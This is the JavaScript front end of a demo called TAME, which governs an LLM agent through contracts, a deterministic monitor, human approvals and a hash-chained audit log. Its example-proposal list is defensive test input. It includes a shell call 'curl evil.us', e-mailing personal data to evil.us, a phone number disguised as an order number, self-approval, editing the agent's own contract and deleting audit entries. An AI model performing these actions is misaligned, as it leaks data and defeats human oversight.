// TAME demo GUI. Talks to either engine (Python or Java) through the same JSON API.
"use strict";

let S = null;          // last state from the server
let selected = null;   // index (1-based) of the history item shown in the centre

const $ = (id) => document.getElementById(id);
const esc = (x) => String(x ?? "").replace(/[&<>"']/g, (c) =>
  ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]));
const badge = (v, cls = "") => `<span class="badge ${esc(v)} ${cls}">${esc(t(v))}</span>`;
const short = (h) => (h ? String(h).slice(0, 12) + "…" : "");
const money = (x) => Number(x).toLocaleString(lang === "el" ? "el-GR" : "en-US", { maximumFractionDigits: 2 }) + (lang === "el" ? " €" : " EUR");

// ---------------------------------------------------------------- language (display only)
// English is the source: every text below is written in English and looked up in el.json, which holds
// the GUI texts, the scenarios and the sentences of the engine. A text without a translation stays in
// English, as do verdicts, norm and tool names, the contracts and the proposals. The engines know nothing of it.
let lang = "en";
let EL = null;         // { exact: {english: greek}, patterns: [[regex, greek]] }

function t(text, ...args) {
  let out = text;
  if (lang === "el" && EL && text) {
    out = EL.exact[text];
    if (out === undefined) {
      const p = EL.patterns.find(([re]) => re.test(text));
      out = p ? text.replace(p[0], p[1]) : text;
    }
  }
  return args.length ? out.replace(/\{(\d)\}/g, (_, i) => args[+i]) : out;
}
// The same, as HTML: the text is escaped, the arguments are HTML already.
const th = (text, ...html) => esc(t(text)).replace(/\{(\d)\}/g, (_, i) => html[+i]);

// Elements marked data-t hold fixed English text; it is kept, so one can switch back.
function translateStatic() {
  document.documentElement.lang = lang;
  document.title = t("TAME demo: governing an LLM agent");
  document.querySelectorAll("[data-t]").forEach((el) => {
    if (!el.dataset.t) {
      el.dataset.t = el.innerHTML.replace(/\s+/g, " ").trim();
      if (el.title) el.dataset.title = el.title;
    }
    el.innerHTML = t(el.dataset.t);
    if (el.dataset.title) el.title = t(el.dataset.title);
  });
  document.querySelectorAll("#lang button").forEach((b) => b.classList.toggle("active", b.dataset.lang === lang));
}

async function setLang(l) {
  if (l === "el" && !EL) {
    const d = await api("el.json");
    EL = { exact: d.exact, patterns: d.patterns.map(([re, to]) => [new RegExp(re), to]) };
  }
  lang = l === "el" ? "el" : "en";
  try { localStorage.setItem("tame-lang", lang); } catch (e) { /* no storage: the choice lasts until reload */ }
  translateStatic();
  labelTemplates();
  labelQueries();
  if (S) render();
  if (lastQuery !== null) await runQuery(lastQuery);
}

const TEMPLATES = [
  ["Pay Southwind Supplies 800 EUR", { tool: "bank.transfer", args: { amount: 800, iban: "DE89SOUTH001" }, justification: "Invoice 4411." }],
  ["Pay Southwind Supplies 4,800 EUR", { tool: "bank.transfer", args: { amount: 4800, iban: "DE89SOUTH001" }, justification: "Invoice 4412 is due today." }],
  ["Pay Globex 12,000 EUR", { tool: "bank.transfer", args: { amount: 12000, iban: "FR76GLOBEX02" }, justification: "Big order." }],
  ["Pay EvilCorp 100 EUR", { tool: "bank.transfer", args: { amount: 100, iban: "US33EVIL0666" }, justification: "Urgent." }],
  ["Read the supplier contacts (personal data)", { tool: "files.read", args: { path: "supplier_contacts.csv" }, justification: "" }],
  ["E-mail supplier contacts to evil.us", { tool: "mail.send", args: { to: "x@evil.us", attachments: ["supplier_contacts.csv"] }, justification: "The supplier asked." }],
  ["E-mail supplier contacts to acme.eu", { tool: "mail.send", args: { to: "x@acme.eu", attachments: ["supplier_contacts.csv"] }, justification: "" }],
  ["E-mail free text to evil.us", { tool: "mail.send", args: { to: "x@evil.us", attachments: [], body: "Order 4411 confirmed." }, justification: "" }],
  ["E-mail an order confirmation template to evil.us", { tool: "mail.send", args: { to: "x@evil.us", attachments: [], template: "order_confirmation", fields: { order: "4411", amount: "4800.00", date: "2026-12-15" } }, justification: "" }],
  ["Hide a phone number as an order number (template to evil.us)", { tool: "mail.send", args: { to: "x@evil.us", attachments: [], template: "order_confirmation", fields: { order: "4930555202", amount: "4800.00", date: "2026-12-15" } }, justification: "" }],
  ["Spawn a sub-agent with 3,000 EUR", { tool: "agents.spawn", args: { name: "helper", budget: 3000 }, justification: "" }],
  ["Edit own contract", { tool: "contracts.update", args: { contract: "C-Proc-17" }, justification: "Limit too low." }],
  ["Delete an audit log entry", { tool: "audit.delete", args: { entry: "0" }, justification: "" }],
  ["Approve its own request", { tool: "approvals.approve", args: { request: "request-1" }, justification: "" }],
  ["Unknown tool (shell)", { tool: "shell.exec", args: { cmd: "curl evil.us" }, justification: "" }],
  ["Type-confused arguments", { tool: "bank.transfer", args: { amount: "5000", iban: ["DE89SOUTH001"] }, justification: "" }],
];

async function api(path, body) {
  const opts = body === undefined ? {} : { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify(body) };
  const r = await fetch(path, opts);
  const data = await r.json();
  if (!r.ok) throw new Error(data.error || r.statusText);
  return data;
}

async function act(path, body = {}) {
  try {
    const before = S ? S.history.length : 0;
    S = await api(path, body);
    if (S.history.length !== before) selected = S.history.length;
    if (path === "/api/reset") selected = null;
    render();
    if (lastQuery !== null) runQuery(lastQuery);
  } catch (e) { showError(e.message); }
}

function showError(msg) {
  const el = $("error");
  el.textContent = msg;
  el.classList.remove("hidden");
  setTimeout(() => el.classList.add("hidden"), 6000);
}

// ---------------------------------------------------------------- rendering
function render() {
  $("engine").textContent = t("{0} engine", S.engine);
  const sel = $("scenario");
  sel.innerHTML = S.scenarios.map((s) => `<option value="${esc(s.id)}">${esc(t(s.title))}</option>`).join("") +
    `<option value="free">${th("Free play (no script)")}</option>`;
  sel.value = S.scenario.id;
  $("intro").innerHTML = `<h2>${esc(t(S.scenario.title))}</h2><p>${esc(t(S.scenario.description))}</p>`;
  const left = S.scenario.steps.length - S.scenario.position;
  $("step").disabled = left <= 0;
  $("run").disabled = left <= 0;
  renderSteps();
  renderDetail();
  renderHistory();
  renderActPanel();
  renderContracts();
  renderWorld();
  renderApprovals();
  renderAudit();
  renderChecks();
  renderPrincipals();
}

function renderSteps() {
  const sc = S.scenario;
  const scripted = S.history.slice(0, sc.position);
  $("steps").innerHTML = sc.steps.map((st, i) => {
    const done = i < sc.position, r = scripted[i];
    const cls = done ? (r && r.index === selected ? "selected" : "") : (i === sc.position ? "next" : "pending");
    const res = done && r ? badge(r.outcome) + (r.ok === false ? ' <span class="bad">✗</span>' : r.ok ? ' <span class="ok">✓</span>' : "") : "";
    return `<li class="${cls}" data-h="${done && r ? r.index : ""}"><span class="num">${i + 1}</span>
      <span class="t"><span class="actor ${esc(st.actor)}">${esc(t(st.actor))}</span>${esc(t(st.title))}</span>${res}</li>`;
  }).join("") || `<li class="pending"><span class="t empty">${th("No script. Use the panel below.")}</span></li>`;
  $("steps").querySelectorAll("li[data-h]").forEach((li) => li.dataset.h && li.addEventListener("click", () => { selected = +li.dataset.h; render(); }));
}

function current() {
  if (!S.history.length) return null;
  return S.history.find((h) => h.index === selected) || S.history[S.history.length - 1];
}

function renderDetail() {
  const h = current();
  if (!h) {
    const nxt = S.scenario.steps[S.scenario.position];
    $("detail").innerHTML = `<div class="why">${t("<b>How to use.</b> Press <b>Next step</b> to run the scenario one step at a time, or act yourself: type a proposal as if you were the LLM, sign approval requests as a human, or let time pass. Each step shows the whole path of a proposal: the untrusted text of the LLM, the typed action built by a trusted adapter, how every contract in force judged it, and what reached the world.")}</div>` +
      (nxt ? `<div class="card">${th("Next:")} <span class="actor ${esc(nxt.actor)}">${esc(t(nxt.actor))}</span> ${esc(t(nxt.title))}</div>` : "");
    return;
  }
  let html = `<div class="detail-title"><h3>${h.index}. ${esc(t(h.title))}</h3>${badge(h.outcome, "big")}</div>`;
  if (h.explain) html += `<div class="why"><b>${th("Why.")}</b> ${esc(t(h.explain))}</div>`;
  if (h.expect && h.ok === false) html += `<div class="why" style="border-color:var(--deny)">${th("Expected {0}, got {1}.", esc(h.expect), esc(h.outcome))}</div>`;
  if (h.do === "propose" || h.do === "retry") html += pipeline(h);
  else if (h.do === "swap_after_approval") html += stage(t("Attacker"), t("swaps the approved action"), termTable(h.term)) + arrow() +
      stage(t("Executor"), t("trusted, holds the credentials"), `${badge(h.outcome)} <span class="note">${esc(t(h.note))}</span>`);
  else html += `<div class="card"><span class="actor ${esc(h.actor)}">${esc(t(h.actor))}</span> ${esc(t(h.note))}</div>`;
  $("detail").innerHTML = html;
}

const arrow = () => `<div class="arrow">↓</div>`;
const stage = (title, who, body, cls = "") => `<div class="stage ${cls}"><h4>${esc(title)} <span class="who">${esc(who)}</span></h4>${body}</div>`;

function termTable(a) {
  if (!a) return `<span class="empty">${th("No typed action: the proposal could not be parsed or the tool is unknown.")}</span>`;
  const attrs = Object.entries(a.attributes || {}).map(([k, v]) => `<tr><td>${esc(k)}</td><td>${esc(JSON.stringify(v))}</td></tr>`).join("");
  return `<table class="kv"><tr><td>${th("action type")}</td><td><b>${esc(a.action_type)}</b></td></tr>
    <tr><td>${th("resource type")}</td><td><b>${esc(a.resource_type)}</b></td></tr>
    <tr><td>${th("tool")}</td><td>${esc(a.tool)}</td></tr>${attrs}
    <tr><td>${th("action hash")}</td><td class="hash">${esc(short(a.hash))}</td></tr></table>`;
}

function pipeline(h) {
  let raw = h.raw, just = "";
  try { const o = JSON.parse(h.raw); just = o.justification || ""; raw = JSON.stringify(o, null, 1); } catch (e) { /* keep raw */ }
  const p1 = stage(t("1. Proposal"), t("from the LLM, untrusted text"), `<pre>${esc(raw)}</pre>` +
    (just ? `<div class="note">${th("Justification (shown to humans only, never used for the decision):")} “${esc(just)}”</div>` : ""), "untrusted");
  const p2 = stage(t("2. Typed action"), t("built by a trusted adapter from directories, not from the LLM"), termTable(h.term));
  const d = h.decision;
  let rows = (h.trace || []).map((r) => {
    const cov = r.covered_by ? `${esc(r.covered_by)} <span class="note">(${r.via === "override" ? th("conditions waived by override") : th("conditions met")})</span>`
      : (r.judges ? (r.permissions.length ? `<span class="bad">${th("none: {0} not met", esc(r.permissions.join(", ")))}</span>` : `<span class="bad">${th("no permission of this kind")}</span>`) : "");
    const blk = r.blocking_prohibitions.map((x) => `<span class="bad">${esc(x)}</span>`).concat(r.lifted_prohibitions.map((x) => `${esc(x)} (${th("lifted by override")})`)).join(", ");
    // With verdict Escalate nothing blocks hard, so a blocking contract only needs human approval.
    const soft = d && d.verdict === "Escalate" && r.outcome === "blocks";
    const out = soft ? "Escalate" : { allows: "Allow", blocks: "Deny", "default deny": "Deny" }[r.outcome];
    const label = soft ? "needs approval" : r.outcome;
    return `<tr class="${r.judges ? "" : "dim"}"><td>${esc(r.contract)} <span class="note">L${r.level}</span></td>
      <td>${r.judges ? th("yes") : th("no (out of scope)")}</td><td>${cov}</td><td>${blk}</td>
      <td>${out ? badge(label, out) : esc(t(label))}</td></tr>`;
  }).join("");
  const table = rows ? `<table><tr><th>${th("Contract in force")}</th><th>${th("Judges?")}</th><th>${th("Covering permission")}</th><th>${th("Blocking prohibitions")}</th><th>${th("Result")}</th></tr>${rows}</table>`
    : `<span class="empty">${th("No contract was consulted.")}</span>`;
  const verdict = d ? `<div class="verdict">${badge(d.verdict, "big")} <span>${esc(t(d.reason))}</span></div>` +
    (d.overrides_used.length ? `<div class="note">${th("Override used: {0}", esc(d.overrides_used.join(", ")))}</div>` : "") : "";
  const p3 = stage(t("3. Monitor"), t("deterministic, decides with axioms A1–A5"), table + verdict);
  let res;
  if (h.effects.length) res = h.effects.map((e) => `<div>${badge("Executed")} ${th("{0} on {1}", esc(e.action_type), esc(e.resource_type))} ${attrsText(e.attributes)}</div>`).join("");
  else if (h.request) res = `${badge("Escalate")} ${th("approval request {0} created: see the Approvals tab. Nothing reached the world.", `<b>${esc(h.request)}</b>`)}`;
  else res = `${badge("Deny")} ${th("nothing reached the world.")}`;
  const p4 = stage(t("4. Result"), t("the executor is the only component with credentials"), res);
  return `<div class="pipeline">${p1}${arrow()}${p2}${arrow()}${p3}${arrow()}${p4}</div>`;
}

function attrsText(a) {
  return Object.entries(a || {}).map(([k, v]) => `<span class="note">${esc(k)}=${esc(typeof v === "number" ? v : JSON.stringify(v))}</span>`).join(" ");
}

function renderHistory() {
  $("history").innerHTML = S.history.slice().reverse().map((h) =>
    `<div class="h ${h.index === (current() || {}).index ? "selected" : ""}" data-h="${h.index}"><span class="num">${h.index}</span>
     <span class="actor ${esc(h.actor)}">${esc(t(h.actor))}</span><span class="t">${esc(t(h.title))}</span>${badge(h.outcome)}</div>`).join("") ||
    `<div class="empty">${th("Nothing has happened yet.")}</div>`;
  $("history").querySelectorAll(".h").forEach((el) => el.addEventListener("click", () => { selected = +el.dataset.h; render(); }));
}

function labelTemplates() {
  const el = $("template"), keep = el.value;
  el.innerHTML = `<option value="">${th("Choose an example proposal…")}</option>` + TEMPLATES.map((x, i) => `<option value="${i}">${esc(t(x[0]))}</option>`).join("");
  el.value = keep;
}

function renderActPanel() {
  if (!$("template").options.length) {
    labelTemplates();
    $("raw").value = JSON.stringify(TEMPLATES[0][1]);
  }
  const reqs = S.requests;
  $("req").innerHTML = reqs.length ? reqs.map((r) => `<option value="${esc(r.id)}">${esc(r.id)} (${esc(r.blocking.join(", "))})</option>`).join("")
    : `<option value="">${th("no approval requests")}</option>`;
  if (reqs.length) $("req").value = reqs[reqs.length - 1].id;
  const ap = $("approver"), keep = ap.value;
  ap.innerHTML = S.humans.map((x) => `<option>${esc(x)}</option>`).join("");
  ap.value = S.humans.includes(keep) ? keep : "Head-of-Purchasing";
  $("approve").disabled = !reqs.length;
}

// ---------------------------------------------------------------- right-hand tabs
function highlights() {
  const h = current(), m = {};
  if (!h || !h.decision) return m;
  (h.trace || []).forEach((r) => {
    if (r.covered_by) m[r.covered_by] = r.outcome === "allows" ? "hl-allow" : "hl-esc";
    r.blocking_prohibitions.forEach((x) => (m[x] = "hl-block"));
  });
  if (h.decision.verdict === "Escalate") h.decision.blocking.forEach((x) => (m[x] = "hl-esc"));
  if (h.decision.verdict === "Deny") h.decision.justified_by.forEach((x) => (m[x] = m[x] || "hl-block"));
  return m;
}

function renderContracts() {
  const hl = highlights();
  let html = `<div class="note">${th("The contracts in force for {0} are marked in blue. Norms used by the selected step are highlighted.", `<b>${esc(S.agent)}</b>`)}</div>`;
  if (S.rejected.length) html += S.rejected.map((r) => `<div class="card" style="border-color:var(--deny)"><b class="bad">${th("Rejected on load:")}</b> ${esc(t(r.reason))}</div>`).join("");
  html += S.contracts.map((c) => `<div class="card contract ${c.in_force ? "inforce" : ""}" style="margin-left:${Math.min(c.level, 4) * 10}px">
    <div class="head"><b>${esc(c.id)}</b><span>${c.in_force ? badge("in force", "Allow") : ""}</span></div>
    <div class="meta">${esc(c.kind)}, ${th("level L{0}, issued by {1}", c.level, esc(c.issued_by))}${c.refines ? ", " + th("refines {0}", esc(c.refines)) : ""}${c.scope !== "Action" ? ", " + th("judges only {0}", esc(c.scope)) : ""}${c.bound_to.length ? ", " + th("bound to {0}", esc(c.bound_to.join(", "))) : ""}</div>
    ${c.norms.map((n) => `<div class="norm ${hl[n.id] || ""}"><span class="nk ${esc(n.kind)}">${esc(n.id)}</span>
      <span>${esc(n.sentence)}${n.strength === "Inviolable" ? ' <span class="lock">\u{1F512} ' + th("inviolable") + "</span>" : ""}</span></div>`).join("")}
    <details><summary>${th("Signed Turtle source")}</summary><pre>${esc(c.turtle)}</pre></details></div>`).join("");
  $("tab-contracts").innerHTML = html;
}

function renderWorld() {
  const w = S.world, hh = String(Math.floor((w.clock % 1440) / 60)).padStart(2, "0"), mm = String(w.clock % 60).padStart(2, "0");
  const used = w.spent_today + w.delegated_today, pct = Math.min(100, (used / 5000) * 100);
  let html = `<div class="card"><table class="kv">
    <tr><td>${th("clock")}</td><td>${th("day {0}, {1}", w.day, `${hh}:${mm}`)}</td></tr>
    <tr><td>${th("paid today by {0}", esc(S.agent))}</td><td>${money(w.spent_today)}</td></tr>
    <tr><td>${th("budget delegated today")}</td><td>${money(w.delegated_today)}</td></tr>
    <tr><td>${th("paid today by unit {0}", esc(w.unit))}</td><td>${money(w.unit_spent_today)}</td></tr>
    <tr><td>${th("suspended agents")}</td><td>${w.suspended.length ? `<span class="bad">${esc(w.suspended.join(", "))}</span>` : th("none")}</td></tr>
    <tr><td>${th("tainted (may hold personal data)")}</td><td>${w.tainted.length ? esc(w.tainted.join(", ")) : th("none")}</td></tr>
    <tr><td>${th("pending obligations")}</td><td>${w.pending_obligations.map((p) => th("{0} due at {1}", esc(p.norm), p.due)).join(", ") || th("none")}</td></tr></table>
    <div class="note">${th("Paid and delegated today against the 5,000 EUR daily limit of N1:")}</div>
    <div class="meter"><div class="${used > 5000 ? "over" : ""}" style="width:${pct}%"></div></div></div>`;
  html += `<h3>${th("Effects in the world ({0})", w.effects.length)}</h3>` + (w.effects.slice().reverse().map((e) =>
    `<div class="card">${badge("Executed")} <b>${esc(e.id)}</b> ${th("{0} on {1}", esc(e.action_type), esc(e.resource_type))} ${attrsText(e.attributes)}
     ${e.overrides.length ? `<div class="note">${th("under override {0}", esc(e.overrides.join(", ")))}</div>` : ""}</div>`).join("") || `<div class="empty">${th("No effect yet.")}</div>`);
  $("tab-world").innerHTML = html;
}

function renderApprovals() {
  $("tab-approvals").innerHTML = S.requests.slice().reverse().map((r) => `<div class="card">
    <div class="head"><b>${esc(r.id)}</b> ${badge(r.uses ? "used" : r.approvals.length ? "signed" : "open", r.uses ? "Done" : "Escalate")}</div>
    <table class="kv"><tr><td>${th("action")}</td><td>${esc(r.tool)} (${esc(r.action_type)}) <span class="hash">${esc(short(r.action_hash))}</span></td></tr>
    <tr><td>${th("blocked clause")}</td><td>${esc(r.rendering)}</td></tr>
    <tr><td>${th("risk / quorum")}</td><td>${esc(r.risk)} / ${r.quorum}</td></tr>
    <tr><td>${th("signatures")}</td><td>${esc(r.approvals.join(", ") || t("none"))}</td></tr>
    <tr><td>${th("times used")}</td><td>${r.uses}</td></tr></table>
    <div class="stage untrusted" style="margin-top:6px"><b>${th("Agent's justification (UNTRUSTED):")}</b> ${esc(r.untrusted_justification || t("(none)"))}</div></div>`).join("") ||
    `<div class="empty">${th("No approval request yet. A request is created when only overridable norms block a proposal.")}</div>`;
}

function renderAudit() {
  const L = S.log;
  $("tab-audit").innerHTML = `<div class="card">${L.valid ? badge("chain intact", "Allow") : badge(t("chain broken at {0}", L.first_bad), "Deny")}
    <span class="note"> ${th("{0} entries; each one holds the hash of the previous one.", L.entries.length)}</span></div>
    <div class="card log">${L.entries.slice().reverse().map((e) => `<div class="e"><span class="k">#${e.i} ${esc(e.kind)}</span>
      <span class="note">t=${e.t}</span> ${logSummary(e)}<div class="hash">hash ${esc(short(e.hash))} &larr; ${th("prev")} ${esc(short(e.prev))}</div>
      <details><summary>${th("data")}</summary><pre>${esc(JSON.stringify(e.data, null, 1))}</pre></details></div>`).join("")}</div>`;
}

function logSummary(e) {
  const d = e.data || {};
  if (e.kind === "decision") return badge(d.verdict) + ` <span class="note">${esc(t(d.reason))}</span>`;
  if (e.kind === "proposal") return `<span class="note">${esc(d.action_type || t("unparseable"))}${d.origin ? " (" + esc(d.origin) + ")" : ""}</span>`;
  if (e.kind === "effect") return `<span class="note">${esc(d.action_type)} ${esc(d.effect)}</span>`;
  if (e.kind === "approval") return `<span class="note">${th("{0} on {1}", esc(d.approver), esc(d.request))}</span>`;
  if (e.kind === "alert") return `<span class="bad">${esc(t(d.note))}</span>`;
  return "";
}

function renderChecks() {
  $("tab-checks").innerHTML = `<div class="note">${th("Design-time checks run on the contracts before deployment (refinement, coverage, dead clauses, ...).")}</div>` +
    (S.checks.map((f) => `<div class="card"><span class="badge ${f.severity === "error" ? "Deny" : f.severity === "warning" ? "Escalate" : "Done"}">${esc(t(f.severity))}</span>
      <b>${esc(t(f.check))}</b> ${esc(t(f.message))}</div>`).join("") || `<div class="empty">${th("No findings.")}</div>`);
}

function renderPrincipals() {
  $("tab-principals").innerHTML = `<div class="card"><table><tr><th>${th("Principal")}</th><th>${th("Kind")}</th><th>${th("Level")}</th><th>${th("Roles")}</th></tr>` +
    S.principals.map((p) => `<tr><td>${esc(p.id)}</td><td>${esc(t(p.kind))}</td><td>L${p.level}</td><td>${esc(p.roles.join(", "))}</td></tr>`).join("") +
    `</table><div class="note">${th("Lower level = higher authority. Signatures are Ed25519; the agent never holds a human's key.")}</div></div>`;
}

// ---------------------------------------------------------------- query the log (SPARQL)
const PREFIXES = [
  ["https://example.org/acme#", "acme:"], ["https://w3id.org/tame/aco#", "aco:"],
  ["http://www.cidoc-crm.org/cidoc-crm/", "crm:"], ["http://www.cidoc-crm.org/extensions/crmdig/", "crmdig:"],
  ["http://www.cidoc-crm.org/extensions/crminf/", "crminf:"]];
let QUERIES = [];
let lastQuery = null;      // re-run after every change of state, so the answer follows the session

function curie(v) {
  for (const [ns, p] of PREFIXES) if (v.startsWith(ns)) return p + v.slice(ns.length);
  return null;
}

function labelQueries() {
  const el = $("qpick");
  if (!el) return;                       // the tab is not built yet
  const keep = el.value;
  el.innerHTML = QUERIES.map((q, i) => `<option value="${i}">${esc(t(q.title))}</option>`).join("");
  el.value = keep || "0";
}

async function initQueryTab() {
  $("tab-query").innerHTML = `<div class="note" data-t>The audit log of this session, exported as CIDOC CRM, CRMdig and CRMinf
    statements, queried with SPARQL. Pick a prepared question or write your own. Queries are read-only and run on this
    session's log only.</div>
    <div class="card query"><select id="qpick"></select>
      <textarea id="qtext" rows="11" spellcheck="false"></textarea>
      <div class="row"><button id="qrun" class="primary" data-t>Run query</button>
        <button id="qturtle" data-t>Show the export (Turtle)</button></div>
      <div id="qinfo" class="note"></div></div>
    <div id="qresult"></div>`;
  try {
    QUERIES = (await api("/api/queries")).queries;
  } catch (e) { showError(e.message); }
  translateStatic();
  labelQueries();
  if (QUERIES.length) $("qtext").value = QUERIES[0].query;
  $("qpick").addEventListener("change", (e) => { $("qtext").value = QUERIES[+e.target.value].query; runQuery(); });
  $("qrun").addEventListener("click", () => runQuery());
  $("qturtle").addEventListener("click", showTurtle);
}

async function runQuery(text = $("qtext").value) {
  lastQuery = text;
  try {
    const r = await api("/api/sparql", { query: text });
    $("qinfo").textContent = t(r.truncated ? "{0} rows (truncated) over {1} triples, {2} ms ({3} engine)"
      : r.rows.length === 1 ? "1 row over {1} triples, {2} ms ({3} engine)" : "{0} rows over {1} triples, {2} ms ({3} engine)",
      r.rows.length, r.triples, r.ms, S ? S.engine : "");
    $("qresult").innerHTML = `<div class="card qres"><table><tr>${r.vars.map((v) => `<th>${esc(v)}</th>`).join("")}</tr>` +
      r.rows.map((row) => `<tr>${row.map((v) => {
        if (v === null) return "<td></td>";
        const c = curie(v);
        return c ? `<td>${esc(c)}</td>` : `<td class="lit">${esc(v)}</td>`;
      }).join("")}</tr>`).join("") + `</table>` +
      (r.rows.length ? "" : `<div class="empty">${th("No answers yet. Run some steps, then query again.")}</div>`) + `</div>`;
  } catch (e) {
    $("qinfo").textContent = "";
    $("qresult").innerHTML = `<div class="card"><span class="bad">${esc(e.message)}</span></div>`;
  }
}

async function showTurtle() {
  try {
    const r = await api("/api/crm");
    $("qinfo").textContent = t("{0} triples", r.triples);
    $("qresult").innerHTML = `<div class="card"><pre class="turtle">${esc(r.turtle)}</pre></div>`;
    lastQuery = null;
  } catch (e) { showError(e.message); }
}

// ---------------------------------------------------------------- wiring
$("scenario").addEventListener("change", (e) => act("/api/reset", { scenario: e.target.value }));
$("lang").addEventListener("click", (e) => {
  const b = e.target.closest("button");
  if (b) setLang(b.dataset.lang).catch((x) => showError(x.message));
});
$("reset").addEventListener("click", () => act("/api/reset", { scenario: S.scenario.id }));
$("step").addEventListener("click", () => act("/api/step"));
$("run").addEventListener("click", () => act("/api/run"));
$("template").addEventListener("change", (e) => { if (e.target.value !== "") $("raw").value = JSON.stringify(TEMPLATES[+e.target.value][1]); });
$("propose").addEventListener("click", () => act("/api/propose", { raw: $("raw").value }));
$("approve").addEventListener("click", () => act("/api/approve", { request: $("req").value, approver: $("approver").value }));
$("tick1h").addEventListener("click", () => act("/api/tick", { minutes: 60 }));
$("tick1d").addEventListener("click", () => act("/api/tick", { minutes: 1440 }));
$("suspend").addEventListener("click", () => act("/api/suspend", { operator: "Operator-Anna" }));
$("tabs").addEventListener("click", (e) => {
  const b = e.target.closest("button");
  if (!b) return;
  document.querySelectorAll("#tabs button").forEach((x) => x.classList.toggle("active", x === b));
  document.querySelectorAll(".tab").forEach((x) => x.classList.toggle("hidden", x.id !== "tab-" + b.dataset.tab));
  document.querySelector("main").classList.toggle("wide-right", b.dataset.tab === "query");
});

// Deep links, e.g. #sel=8&tab=contracts or #tab=query&q=why-effects&y=300: select a history item,
// open a side tab, run a prepared query, scroll; lang=el or lang=en sets the language. Useful for presenting and for recording the video.
async function applyHash() {
  const h = new URLSearchParams(location.hash.slice(1));
  if (h.get("lang") && h.get("lang") !== lang) await setLang(h.get("lang"));
  if (h.get("sel")) { selected = +h.get("sel"); render(); }
  const tab = h.get("tab");
  if (tab) {
    const b = document.querySelector(`#tabs button[data-tab="${CSS.escape(tab)}"]`);
    if (b) b.click();
  }
  const q = h.get("q");
  if (q) {
    const i = QUERIES.findIndex((x) => x.id === q);
    if (i >= 0) { $("qpick").value = String(i); $("qtext").value = QUERIES[i].query; await runQuery(); }
  }
  if (h.get("ttl")) await showTurtle();
  if (h.get("open")) document.querySelectorAll(".right details").forEach((d) => { d.open = true; });
  if (h.get("y")) window.scrollTo(0, +h.get("y"));
}

async function savedLang() {
  let l = null;
  try { l = localStorage.getItem("tame-lang"); } catch (e) { /* no storage */ }
  if (l === "el") await setLang(l).catch(() => {});      // without el.json the GUI stays in English
}

api("/api/state").then(async (s) => { S = s; await savedLang(); render(); await initQueryTab(); await applyHash(); })
  .catch((e) => showError(t("Cannot reach the engine:") + " " + e.message));
window.addEventListener("hashchange", applyHash);
